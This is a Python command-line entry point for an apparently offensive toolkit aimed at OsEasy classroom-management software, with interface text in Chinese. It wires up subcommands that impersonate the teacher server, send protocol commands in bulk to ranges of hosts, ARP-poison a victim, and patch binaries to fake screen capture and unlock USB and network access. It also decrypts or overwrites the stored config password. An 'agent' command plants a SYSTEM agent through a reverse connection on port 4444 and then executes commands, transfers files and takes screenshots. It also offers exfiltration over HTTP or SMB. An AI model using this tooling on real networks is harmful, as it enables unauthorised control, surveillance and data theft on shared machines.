# -*- coding: utf-8 -*-
"""命令行入口：oseasy <子命令>。与 GUI 共享同一套 services/patch 实现。"""
from __future__ import annotations

import argparse
import json
import os
import sys


def _log(text, tag="info"):
    print(text)


def cmd_selftest(_args):
    from .gui import app as gui_app
    return gui_app.selftest()


def cmd_teacher(args):
    from .services import teacher as T
    opts = T.TeacherOptions(
        listen=args.listen, handshake=args.handshake, teacher_ip=args.teacher_ip,
        student_ip=args.student_ip, student_name=args.student_name,
        controller_port=args.controller_port, policy=args.policy,
        script=args.script, replay=args.replay, heartbeat=args.heartbeat,
        duration=args.duration, once=args.once,
        broadcast_channel=args.broadcast_channel, broadcast_interval=args.broadcast_interval)
    srv = T.TeacherServer(opts, on_log=_log,
                          on_frame=lambda d, cmd, f1, f2, f3, p, note="":
                          _log(__import__("oseasy_toolkit.core.protocol", fromlist=["x"]).frame_line(">>" if d == "out" else "<<", cmd, f1, f2, f3, p)))
    srv.start()
    try:
        while srv.running:
            __import__("time").sleep(0.5)
    except KeyboardInterrupt:
        srv.stop()
    return 0


def cmd_student(args):
    import time
    from .services import student as S
    opts = S.StudentOptions(server=args.server, ip=args.ip, user=args.user,
                            pc=args.pc, mac=args.mac, seat=args.seat,
                            heartbeat=args.heartbeat, jpeg_path=args.jpeg,
                            allow_exec=args.exec, exec_timeout=args.exec_timeout)
    cli = S.StudentClient(opts, on_log=_log,
                          on_frame=lambda d, c, f1, f2, f3, p, note="":
                          _log(__import__("oseasy_toolkit.core.protocol", fromlist=["x"]).frame_line("<<", c, f1, f2, f3, p)))
    cli.start()
    try:
        time.sleep(args.timeout)
    finally:
        cli.stop()
    return 0


def cmd_zero(args):
    import time
    from .services import zero_file as Z
    opts = Z.ZeroFileOptions(listen=args.listen, teacher_ip=args.teacher_ip,
                             exfil=args.exfil, http_bind=args.http_bind,
                             http_url=args.http_url, smb_share=args.smb_share,
                             policy=args.policy)
    op = Z.ZeroFileOperator(opts, on_log=_log).start()
    try:
        if not op.server.clients:
            _log("等待学生连接 %ss …" % args.wait)
            end = time.time() + args.wait
            while time.time() < end and not op.server.clients:
                time.sleep(0.3)
        if op.server.clients:
            op.send_commands(args.cmd)
        else:
            _log("没有学生连接", "err")
        time.sleep(max(0.0, args.linger))
    finally:
        op.stop()
    return 0


def cmd_mmpc(args):
    from .catalog import mmpc9030 as M
    from .core import net as NET
    from .services import mmpc9030 as S
    if args.list_presets:
        _log("key                风险   步骤  名称")
        for p in M.PRESETS:
            _log("%-18s %-5s %-5d %s" % (p["key"], p["risk"], len(p["steps"]), p["name"]))
        return 0
    if args.preset:
        preset = M.preset(args.preset)
        if preset is None:
            _log("未知预设: %s（可用: %s）" % (
                args.preset, ", ".join(p["key"] for p in M.PRESETS)))
            return 2
        if preset["risk"] in ("高", "极高") and not args.yes:
            print("预设「%s」风险为 %s，需加 --yes 确认已获授权。"
                  % (preset["name"], preset["risk"]), file=sys.stderr)
            return 2
        targets = NET.parse_targets(args.targets) if args.targets else [args.host]
        if not targets:
            _log("没有有效目标")
            return 2
        _log("预设「%s」→ %d 个目标，%d 个步骤" % (
            preset["name"], len(targets), len(preset["steps"])))
        total_fail = 0
        workers = max(1, int(getattr(args, "workers", 16) or 16))
        _log("并发 %d（同一目标内步骤仍严格按序）" % workers)
        try:
            out = S.run_preset_many(preset, targets, port=args.port,
                                    timeout=args.timeout, workers=workers)
        except Exception as exc:
            _log("执行失败: %s" % exc)
            return 1
        for host, rows in out:
            _log("[%s]" % host)
            for step, res in rows:
                if res["error"]:
                    total_fail += 1
                    _log("  %-18s 失败: %s" % (step["type"], res["error"]))
                    continue
                _log("  %-18s 已发送 (%d B)" % (step["type"], res["bytes"]))
                for rep in res["replies"]:
                    _log("      <- %r" % rep["text"])
        return 0 if not total_fail else 1
    if not args.type:
        _log("需要 --type，或使用 --preset / --list-presets")
        return 2
    cmd = M.get(args.type)
    if cmd is None:
        _log("未知命令: %s" % args.type)
        return 2
    values = {}
    if args.json:
        values = json.loads(args.json)
    elif args.field:
        for item in args.field:
            k, _, v = item.partition("=")
            values[k] = v
    obj = S.build_payload(cmd, values)
    ok, size, msg = S.check_payload(obj)
    _log(S.serialize(obj))
    if not ok:
        _log(msg)
        return 2
    targets = NET.parse_targets(args.targets) if args.targets else [args.host]
    if not targets:
        _log("没有有效目标")
        return 2
    sent = failed = replies = 0
    for idx, host in enumerate(targets, 1):
        prefix = "[%d/%d] " % (idx, len(targets)) if len(targets) > 1 else ""
        res = S.send_one(host, args.port, obj, timeout=args.timeout,
                         want_reply=bool(args.reply))
        if res["error"]:
            failed += 1
            _log("%s%s 失败: %s" % (prefix, host, res["error"]))
            continue
        sent += 1
        _log("%s%s → %s (%d B)" % (prefix, host, cmd["type"], res["bytes"]))
        for rep in res["replies"]:
            replies += 1
            _log("    <- %s %r" % (rep["from"], rep["text"]))
        if args.reply and not res["replies"]:
            _log("    <- 无回包（超时）")
    if len(targets) > 1:
        _log("汇总: %d 个目标，成功 %d，失败 %d，回包 %d"
             % (len(targets), sent, failed, replies))
    return 0 if sent else 1


def cmd_regress(args):
    from .services import mmpc_regress
    return mmpc_regress.run_regress(args.outdir)


def cmd_liss(args):
    from .catalog import lisshelper8045 as L
    from .core import net as NET
    from .services import lisshelper as LS
    if args.probe:
        if args.targets:
            _log("探针按单个目标运行，--targets 已忽略（当前 --host=%s）" % args.host)
        return 0 if LS.probe(args.outdir, host=args.host)["status"] in ("PASS", "BLOCKED") else 1
    cmd = L.get(args.type)
    if cmd is None:
        _log("未知命令: %s" % args.type)
        return 2
    values = json.loads(args.json) if args.json else {}
    obj = LS.build_payload(cmd, values)
    targets = NET.parse_targets(args.targets) if args.targets else [args.host]
    if not targets:
        _log("没有有效目标")
        return 2
    sent = failed = replies = 0
    for idx, host in enumerate(targets, 1):
        prefix = "[%d/%d] " % (idx, len(targets)) if len(targets) > 1 else ""
        res = LS.send_one(host, args.port, obj, timeout=args.timeout,
                          want_reply=bool(cmd.get("replies")))
        if res["error"]:
            failed += 1
            _log("%s%s 失败: %s" % (prefix, host, res["error"]))
            continue
        sent += 1
        _log("%s%s → %s (%d B)" % (prefix, host, cmd["type"], res["bytes"]))
        for rep in res["replies"]:
            replies += 1
            _log("    <- %r" % rep["text"])
        if cmd.get("replies") and not res["replies"]:
            _log("    <- 无回包（超时）")
    if len(targets) > 1:
        _log("汇总: %d 个目标，成功 %d，失败 %d，回包 %d"
             % (len(targets), sent, failed, replies))
    return 0 if sent else 1


def cmd_arp(args):
    from .services import arp as A
    if args.action == "lab":
        return A.run_lab(out_path=args.out, keep=args.keep)
    if args.action == "poison":
        frame = A.poison(args.iface, args.victim, args.victim_mac, args.teacher_ip,
                         interval=args.interval, count=args.count, dry_run=args.dry_run,
                         on_log=_log)
        if args.dry_run:
            _log(frame.hex())
        return 0
    if args.action == "restore":
        A.restore(args.iface, args.victim, args.victim_mac, args.teacher_ip,
                  args.teacher_mac, on_log=_log)
        return 0
    return 2

def cmd_scan(args):
    from .core import net as NET
    from .services import discovery as D
    if not args.yes:
        if sys.stdin.isatty():
            ans = input("将扫描本机所在网段（仅限已授权网络）。继续? [y/N] ")
            if ans.strip().lower() not in ("y", "yes"):
                return 1
        else:
            print("非交互运行需加 --yes 确认仅扫描已授权网段。", file=sys.stderr)
            return 2
    try:
        targets = D.scan_targets(cidr=args.cidr or None,
                                 targets=NET.parse_targets(args.targets) if args.targets else None)
    except Exception as exc:
        print("目标错误: %s" % exc, file=sys.stderr)
        return 2
    rows = D.scan(targets=targets, mode=args.mode, timeout=args.timeout,
                  workers=args.workers, mmpc_port=args.mmpc_port,
                  liss_port=args.liss_port, teacher_port=args.teacher_port)
    if args.os_easy_only:
        rows = [r for r in rows if r["kind"] == "os-easy"]
    if args.json:
        import json as _json
        with open(args.json, "w", encoding="utf-8") as f:
            _json.dump(rows, f, ensure_ascii=False, indent=1)
    if args.print_hosts:
        for r in rows:
            print(r["ip"])
        print("共 %d 台" % len(rows), file=sys.stderr)
    else:
        print(D.format_table(rows))
    return 0


def cmd_patch(args):
    from .patch import broadcast, crypto, engine, memory, runtime_unlock, shellcode, tables, verify
    d = args.dir
    if args.verify or args.list:
        rep = verify.report(d)
        print(verify.format_report(rep) if args.verify else json.dumps(rep, ensure_ascii=False, indent=1))
        return 0
    apply_keys = None
    if args.apply:
        apply_keys = [k.strip() for k in args.apply.split(",") if k.strip()]
    elif args.apply_safe:
        apply_keys = ([s["key"] for s in tables.SOLUTIONS]
                      + [t["key"] for t in tables.EXTRA_TARGETS])
    if apply_keys is not None:
        if args.dry_run:
            _log("dry-run：只报告将要改动的内容，不写文件")
        for key in apply_keys:
            sol = next((s for s in tables.SOLUTIONS if s["key"] == key), None)
            if sol:
                if args.dry_run:
                    state, _tag = engine.solution_state_for_dir(d, sol)
                    _log("%s: [dry] 当前 %s → %s" % (
                        key, state, "将修改" if state == "未修改" else "跳过"))
                    continue
                ok, msg = engine.apply_solution(d, sol)
                _log("%s: %s %s" % (key, "OK" if ok else "FAIL", msg))
                continue
            tgt = engine.target_for(key)
            if tgt:
                if args.dry_run:
                    state, _tag = engine.target_state(d, tgt)
                    _log("%s: [dry] 当前 %s" % (key, state))
                    continue
                _log("%s: %s" % (key, engine.apply_target(d, tgt, _log)))
                continue
            if key == "mmpc_file":
                if args.dry_run:
                    _log("mmpc_file: [dry] 跳过（需先停 MMPC 服务）")
                    continue
                _log("mmpc_file: %s" % engine.mmpc_file_patch(d, _log))
                continue
            _log("未知目标: %s" % key)
        verify.invalidate(d)
        return 0
    if args.restore:
        for key in args.restore.split(","):
            sol = next((s for s in tables.SOLUTIONS if s["key"] == key), None)
            if sol:
                ok, msg = engine.restore_solution(d, sol)
                _log("%s: %s" % (key, msg))
                continue
            tgt = engine.target_for(key)
            if tgt:
                engine.restore_target(d, tgt, _log)
                continue
            if key == "mmpc_file":
                engine.mmpc_file_restore(d, _log)
                continue
            _log("未知目标: %s" % key)
        return 0
    if args.export:
        rep = verify.report(d)
        blob = json.dumps({"dir": d, "summary": verify.summary(rep), "report": rep},
                          ensure_ascii=False, indent=1, default=str)
        if args.export == "-":
            print(blob)
        else:
            with open(args.export, "w", encoding="utf-8") as fh:
                fh.write(blob)
            _log("报告已导出 %s" % args.export)
        return 0
    if args.backups:
        rows = verify.backup_files(d)
        for row in rows:
            _log("%-34s %10s  %s" % (row["name"], row["size"],
                                     "原文件存在" if row["original_exists"] else "原文件缺失"))
        _log("# %d 个备份文件" % len(rows))
        return 0
    if args.rollback_all:
        rows = verify.backup_files(d)
        if not rows:
            _log("该目录没有备份文件（.bak）")
            return 1
        ok_all = True
        for row in rows:
            ok, msg = verify.restore_backup(row["path"], row["original"])
            _log(msg)
            ok_all = ok_all and ok
        verify.invalidate(d)
        return 0 if ok_all else 1
    if args.mmpc_file:
        return 0 if engine.mmpc_file_patch(d, _log) else 1
    if args.mem:
        spec = next((s for s in tables.MEM_PATCHES if s["num"] == args.mem), None)
        if not spec:
            _log("未知编号: %s" % args.mem)
            return 2
        return 0 if memory.mem_patch_full(spec, _log, enable=True) else 1
    if args.mem_restore:
        spec = next((s for s in tables.MEM_PATCHES if s["num"] == args.mem_restore), None)
        if not spec:
            _log("未知编号: %s" % args.mem_restore)
            return 2
        return 0 if memory.mem_patch_full(spec, _log, enable=False) else 1
    if args.fake_screen:
        tgt = engine.target_for("screencap_fake")
        return 0 if shellcode.apply_fake_screen(d, tgt, args.fake_screen, _log) else 1
    if args.usb_unlock:
        return 0 if runtime_unlock.usb_unlock_full(_log) else 1
    if args.net_unlock:
        return 0 if runtime_unlock.net_enable_full(_log) else 1
    if args.crypto_read:
        pp, src = crypto.passphrase(args.student_exe or None, args.conf)
        _log("passphrase: %s" % src)
        blob = bytes.fromhex(crypto.conf_field(open(args.conf, "rb").read()))
        _log("password: %r" % crypto.decrypt(blob, pp).decode("utf-8", "replace"))
        return 0
    if args.crypto_set:
        pp, _src = crypto.passphrase(args.student_exe or None, args.conf)
        blob = crypto.encrypt(args.crypto_set.encode("utf-8"), pp)
        sig = crypto.conf_write(args.conf, blob, resign=True)
        _log("written, sig=%s" % sig)
        return 0
    if args.broadcast:
        src, dst = args.broadcast
        data = bytearray(open(src, "rb").read())
        points = broadcast.SCHEMES[args.scheme]
        errs = broadcast.verify_points(data, points)
        if errs:
            for e in errs:
                _log(e)
            return 1
        applied = broadcast.apply_points(data, points)
        if args.dry_run:
            _log("dry-run: %d points" % len(applied))
            return 0
        open(dst, "wb").write(bytes(data))
        _log("written %s (%d points)" % (dst, len(applied)))
        return 0
    _log("没有指定操作，使用 --list/--verify 先看状态")
    return 0


def cmd_pcap(args):
    from .capture import pcap
    return pcap.main([args.action] + args.pcaps + ["-o", args.outdir])


def cmd_decompiled(args):
    from .analysis import index_decompiled, make_catalog, pc2
    recs = pc2.load(args.jsonl)
    if args.action == "stats":
        sizes = sorted(len(r.get("pseudocode") or "") for r in recs)
        empty = sum(1 for s in sizes if s == 0)
        print("records %d  empty %d  bytes %d  max %d" % (
            len(recs), empty, sum(sizes), sizes[-1] if sizes else 0))
    elif args.action == "show":
        for r in [x for x in recs if str(x.get("address")) == args.query][:8] or \
                 [x for x in recs if args.query.lower() in (x.get("name") or "").lower()][:8]:
            print("ADDR %s NAME %s" % (r.get("address"), r.get("name")))
            print(r.get("pseudocode") or "(empty)")
    elif args.action == "grep":
        import re
        rx = re.compile(args.query)
        hits = 0
        for r in recs:
            body = r.get("pseudocode") or ""
            if rx.search(body):
                hits += 1
                print("--- %s %s" % (r.get("address"), r.get("name")))
                for line in body.splitlines():
                    if rx.search(line):
                        print("   " + line.strip()[:200])
        print("# %d matched" % hits)
    elif args.action == "calls":
        import re
        for r in [x for x in recs if str(x.get("address")) == args.query][:4]:
            tg = sorted(set(re.findall(r"\b(FUN_[0-9a-f]+)\s*\(", r.get("pseudocode") or "")))
            print(r.get("address"), r.get("name"), len(tg))
            print(" ".join(tg))
    elif args.action == "index":
        stats = index_decompiled.build(args.jsonl, args.strings, args.out, os.path.basename(args.jsonl))
        print(json.dumps(stats, ensure_ascii=False, indent=1))
    elif args.action == "catalog":
        print(make_catalog.build(os.path.dirname(args.jsonl), args.out, "函数目录", os.path.basename(args.jsonl)))
    return 0


def cmd_peinfo(args):
    from .analysis import peinfo
    for path in args.paths:
        r = peinfo.parse(path)
        print(json.dumps({k: r[k] for k in ("image_base", "pe64", "entry", "dllname", "pdb")},
                         ensure_ascii=False, indent=1))
        print("exports", len(r["exports"]), "imports", len(r["imports"]), "delay", len(r["delay"]))
    return 0


def cmd_rea(args):
    from .analysis import rea
    if args.action == "daemon":
        rea.run_daemon(args.target, args.workdir)
        return 0
    res = rea.call_via_daemon(args.workdir, args.tool, json.loads(args.args or "{}"),
                              timeout=args.timeout)
    print(json.dumps(res, ensure_ascii=False, indent=1)[:200000])
    return 0


def cmd_agent(args):
    """投放 SYSTEM Agent 并执行一次性命令（CLI 与 GUI 共用 services/agent.py）。"""
    from .core.protocol import local_ip
    from .services import agent as A
    from .services import mmpc9030 as S

    if not args.yes:
        _log("投放 Agent 属高风险动作：确认目标已获授权后加 --yes 再执行")
        return 2
    host = (args.host or "").strip()
    if not host:
        _log("缺少 --host")
        return 2
    ip = args.local_ip or local_ip()
    auto = not args.no_auto_port
    sess = A.AgentSession(bind=args.bind,
                          http_port=0 if auto else args.http_port,
                          exfil_port=0 if auto else args.exfil_port,
                          rev_port=0 if auto else args.rev_port,
                          accept_timeout=args.wait, on_log=_log,
                          mode=args.mode, interp=args.interp)
    try:
        ports = sess.start(ip)
        _log("本机 %s；端口 脚本 %d / 回传 %d / 反连 %d；模式 %s"
             % (ip, ports["http"], ports["exfil"], ports["rev"], args.mode))
        cmd3 = sess.cmd3(ip)
        _log("启动命令: %s" % cmd3)
        res = S.deploy_agent_cmd3(host, cmd3)
        _log("killallproc → %s sent=%s err=%s"
             % (host, res.get("sent"), res.get("error")))
        if not res.get("sent"):
            return 1
        _log("等待 Agent 反连 %s:%d（最多 %ss）…" % (ip, ports["rev"], args.wait))
        if not sess.wait(args.wait):
            _log("等待失败: %s" % (sess.error or "未知原因"))
            return 1
        agent = sess.agent
        _log("已连接: %s" % (agent.greeting or ""))
        if args.info or not any([args.exec_cmd, args.ls, args.get, args.put, args.shot]):
            _log("identity: %s" % " | ".join(agent.info()))
        for cmd in (args.exec_cmd or []):
            _log("$ %s" % cmd)
            print(agent.exec_cmd(cmd).rstrip())
        if args.ls:
            for entry in agent.ls(args.ls):
                _log("  %-40s %10s  %s" % (entry["name"],
                                           "-" if entry["dir"] else S.natural_size(entry["size"]),
                                           S.ticks_to_str(entry["ticks"])))
        if args.get:
            remote, local = args.get
            local = local or os.path.basename(remote.replace("\\", "/"))
            n = agent.download(remote, local,
                               progress=lambda d, t: None)
            _log("下载 %s → %s (%s)" % (remote, local, S.natural_size(n)))
        if args.put:
            local, remote = args.put
            remote = remote or os.path.basename(local)
            n = agent.put_file(local, remote)
            _log("上传 %s → %s (%s)" % (local, remote, S.natural_size(n)))
        if args.shot:
            data = agent.shot()
            with open(args.shot, "wb") as fh:
                fh.write(data)
            _log("截图 %s (%s)" % (args.shot, S.natural_size(len(data))))
        return 0
    finally:
        sess.stop()


def build_parser():
    p = argparse.ArgumentParser(prog="oseasy", description="OsEasy-ToolKit CLI")
    sub = p.add_subparsers(dest="cmd", required=True)

    sub.add_parser("selftest").set_defaults(func=cmd_selftest)
    sub.add_parser("gui").set_defaults(func=lambda a: __import__("oseasy_toolkit.gui.app", fromlist=["main"]).main([]))

    t = sub.add_parser("teacher")
    t.add_argument("--listen", default="0.0.0.0:9003")
    t.add_argument("--handshake", action="store_true")
    t.add_argument("--teacher-ip"); t.add_argument("--student-ip"); t.add_argument("--student-name")
    t.add_argument("--controller-port", type=int, default=8040)
    t.add_argument("--policy", default="none", choices=["none", "clear", "default"])
    t.add_argument("--script"); t.add_argument("--replay")
    t.add_argument("--heartbeat", type=float, default=5.0)
    t.add_argument("--duration", type=float, default=0)
    t.add_argument("--once", action="store_true")
    t.add_argument("--broadcast-channel", type=int, default=0)
    t.add_argument("--broadcast-interval", type=float, default=3.0)
    t.set_defaults(func=cmd_teacher)

    s = sub.add_parser("student")
    s.add_argument("--server", default="127.0.0.1:9003")
    s.add_argument("--ip"); s.add_argument("--user"); s.add_argument("--pc"); s.add_argument("--mac")
    s.add_argument("--seat", type=int, default=10)
    s.add_argument("--heartbeat", type=float, default=0)
    s.add_argument("--jpeg", default=None)
    s.add_argument("--exec", action="store_true")
    s.add_argument("--exec-timeout", type=float, default=30)
    s.add_argument("--timeout", type=float, default=60)
    s.set_defaults(func=cmd_student)

    z = sub.add_parser("zero")
    z.add_argument("--listen", default="0.0.0.0:9003")
    z.add_argument("--teacher-ip", default=None)
    z.add_argument("--cmd", action="append", default=[])
    z.add_argument("--exfil", default="http", choices=["http", "smb", "none"])
    z.add_argument("--http-bind", default="0.0.0.0:8080")
    z.add_argument("--http-url"); z.add_argument("--smb-share")
    z.add_argument("--policy", default="none", choices=["none", "clear", "default"])
    z.add_argument("--wait", type=float, default=120)
    z.add_argument("--linger", type=float, default=5)
    z.set_defaults(func=cmd_zero)

    m = sub.add_parser("mmpc")
    m.add_argument("--host", default="127.0.0.1")
    m.add_argument("--targets", default="",
                   help="批量目标：逗号/分号/空格分隔，支持 10.0.0.5-20 或 10.0.0.5-10.0.0.9")
    m.add_argument("--port", type=int, default=9030)
    m.add_argument("--type", default=None)
    m.add_argument("--preset", default=None,
                   help="执行预设组合（见 --list-presets）")
    m.add_argument("--workers", type=int, default=16,
                   help="批量并发目标数（同一目标内步骤仍按序）")
    m.add_argument("--list-presets", action="store_true")
    m.add_argument("--yes", action="store_true",
                   help="预设风险为高/极高时确认已获授权")
    m.add_argument("--json", default=None)
    m.add_argument("--field", action="append", default=[])
    m.add_argument("--reply", action="store_true")
    m.add_argument("--timeout", type=float, default=1.5)
    m.set_defaults(func=cmd_mmpc)

    r = sub.add_parser("mmpc-regress")
    r.add_argument("outdir", nargs="?", default=".")
    r.set_defaults(func=cmd_regress)

    l = sub.add_parser("liss")
    l.add_argument("--host", default="127.0.0.1")
    l.add_argument("--targets", default="",
                   help="批量目标：逗号/分号/空格分隔，支持 10.0.0.5-20 或 10.0.0.5-10.0.0.9")
    l.add_argument("--port", type=int, default=8045)
    l.add_argument("--type", default="check-liss-sdk")
    l.add_argument("--json", default=None)
    l.add_argument("--timeout", type=float, default=1.2)
    l.add_argument("--probe", action="store_true")
    l.add_argument("--outdir", default="probe8045_output")
    l.set_defaults(func=cmd_liss)

    a = sub.add_parser("arp")
    a.add_argument("action", choices=["poison", "restore", "lab"])
    a.add_argument("--iface", default="eth0")
    a.add_argument("--victim", default="10.13.0.57")
    a.add_argument("--victim-mac", default="02:00:00:00:00:0b")
    a.add_argument("--teacher-ip", default="10.13.0.200")
    a.add_argument("--teacher-mac", default="02:00:00:00:00:0c")
    a.add_argument("--interval", type=float, default=2.0)
    a.add_argument("--count", type=int, default=0)
    a.add_argument("--dry-run", action="store_true")
    a.add_argument("--out", default="/tmp/arp_lab.json")
    a.add_argument("--keep", action="store_true")
    a.set_defaults(func=cmd_arp)

    sc = sub.add_parser("scan")
    sc.add_argument("--cidr", default="", help="网段，如 192.168.1.0/24；空=自动识别")
    sc.add_argument("--targets", default="", help="显式目标（逗号/范围），与 --cidr 互斥")
    sc.add_argument("--mode", default="udp9030",
                    choices=["udp9030", "udp8045", "os-easy", "auto", "icmp", "arp"])
    sc.add_argument("--timeout", type=float, default=0.7)
    sc.add_argument("--workers", type=int, default=64)
    sc.add_argument("--mmpc-port", type=int, default=9030)
    sc.add_argument("--liss-port", type=int, default=8045)
    sc.add_argument("--teacher-port", type=int, default=9003)
    sc.add_argument("--os-easy-only", action="store_true")
    sc.add_argument("--print-hosts", action="store_true", help="每行一个 IP，便于管道")
    sc.add_argument("--json", default=None)
    sc.add_argument("--yes", action="store_true", help="跳过授权确认（脚本用）")
    sc.set_defaults(func=cmd_scan)

    ag = sub.add_parser("agent")
    ag.add_argument("--host", required=True, help="目标 IP（已获授权）")
    ag.add_argument("--bind", default="0.0.0.0")
    ag.add_argument("--local-ip", default=None, help="本机回连地址（多网卡时指定）")
    ag.add_argument("--no-auto-port", action="store_true", help="关闭自动端口")
    ag.add_argument("--http-port", type=int, default=8080)
    ag.add_argument("--exfil-port", type=int, default=0)
    ag.add_argument("--rev-port", type=int, default=4444)
    ag.add_argument("--wait", type=int, default=120, help="等待反连秒数")
    ag.add_argument("--mode", default="powershell", choices=["powershell", "python"],
                    help="目标端脚本模式")
    ag.add_argument("--interp", default="auto",
                    choices=["auto", "python", "py -3", "python3"],
                    help="python 模式下使用的解释器")
    ag.add_argument("--info", action="store_true", help="打印目标身份信息")
    ag.add_argument("--exec", dest="exec_cmd", action="append", metavar="CMD")
    ag.add_argument("--ls", default=None, metavar="PATH")
    ag.add_argument("--get", nargs="+", metavar=("REMOTE", "LOCAL"))
    ag.add_argument("--put", nargs="+", metavar=("LOCAL", "REMOTE"))
    ag.add_argument("--shot", default=None, metavar="PNG")
    ag.add_argument("--yes", action="store_true", help="确认已获授权")
    ag.set_defaults(func=cmd_agent)

    pa = sub.add_parser("patch")
    pa.add_argument("--dir", default=".")
    pa.add_argument("--list", action="store_true")
    pa.add_argument("--verify", action="store_true")
    pa.add_argument("--apply", default=None)
    pa.add_argument("--apply-safe", action="store_true",
                    help="应用全部文件方案与扩展目标（不含需停服务的 MMPC 文件 patch）")
    pa.add_argument("--restore", default=None)
    pa.add_argument("--backups", action="store_true", help="列出 .bak 备份")
    pa.add_argument("--rollback-all", action="store_true", help="用全部 .bak 回滚")
    pa.add_argument("--export", default=None, help="导出 JSON 报告，- 表示标准输出")
    pa.add_argument("--mem", default=None)
    pa.add_argument("--mem-restore", default=None)
    pa.add_argument("--mmpc-file", action="store_true")
    pa.add_argument("--fake-screen", default=None)
    pa.add_argument("--usb-unlock", action="store_true")
    pa.add_argument("--net-unlock", action="store_true")
    pa.add_argument("--conf", default="core.conf")
    pa.add_argument("--student-exe", default=None)
    pa.add_argument("--crypto-read", action="store_true")
    pa.add_argument("--crypto-set", default=None)
    pa.add_argument("--broadcast", nargs=2, metavar=("IN", "OUT"))
    pa.add_argument("--scheme", default="E", choices=["B", "C", "E"])
    pa.add_argument("--dry-run", action="store_true")
    pa.set_defaults(func=cmd_patch)

    pc = sub.add_parser("pcap")
    pc.add_argument("action", choices=["analyze", "small", "dissect9003", "media"])
    pc.add_argument("pcaps", nargs="+")
    pc.add_argument("-o", "--outdir", default="pcap_out")
    pc.set_defaults(func=cmd_pcap)

    dc = sub.add_parser("decompiled")
    dc.add_argument("action", choices=["stats", "show", "grep", "calls", "index", "catalog"])
    dc.add_argument("--jsonl", required=True)
    dc.add_argument("--query", default="")
    dc.add_argument("--strings", default=None)
    dc.add_argument("--out", default="index_out")
    dc.set_defaults(func=cmd_decompiled)

    pi = sub.add_parser("peinfo")
    pi.add_argument("paths", nargs="+")
    pi.set_defaults(func=cmd_peinfo)

    re_p = sub.add_parser("rea")
    re_p.add_argument("action", choices=["daemon", "call"])
    re_p.add_argument("--target", default=None)
    re_p.add_argument("--workdir", default="rea_work")
    re_p.add_argument("--tool", default="list_procedures")
    re_p.add_argument("--args", default="{}")
    re_p.add_argument("--timeout", type=float, default=1800)
    re_p.set_defaults(func=cmd_rea)
    return p


def main(argv=None):
    parser = build_parser()
    args = parser.parse_args(argv)
    try:
        return args.func(args) or 0
    except KeyboardInterrupt:
        return 130
    except Exception as exc:
        print("error: %s" % exc, file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())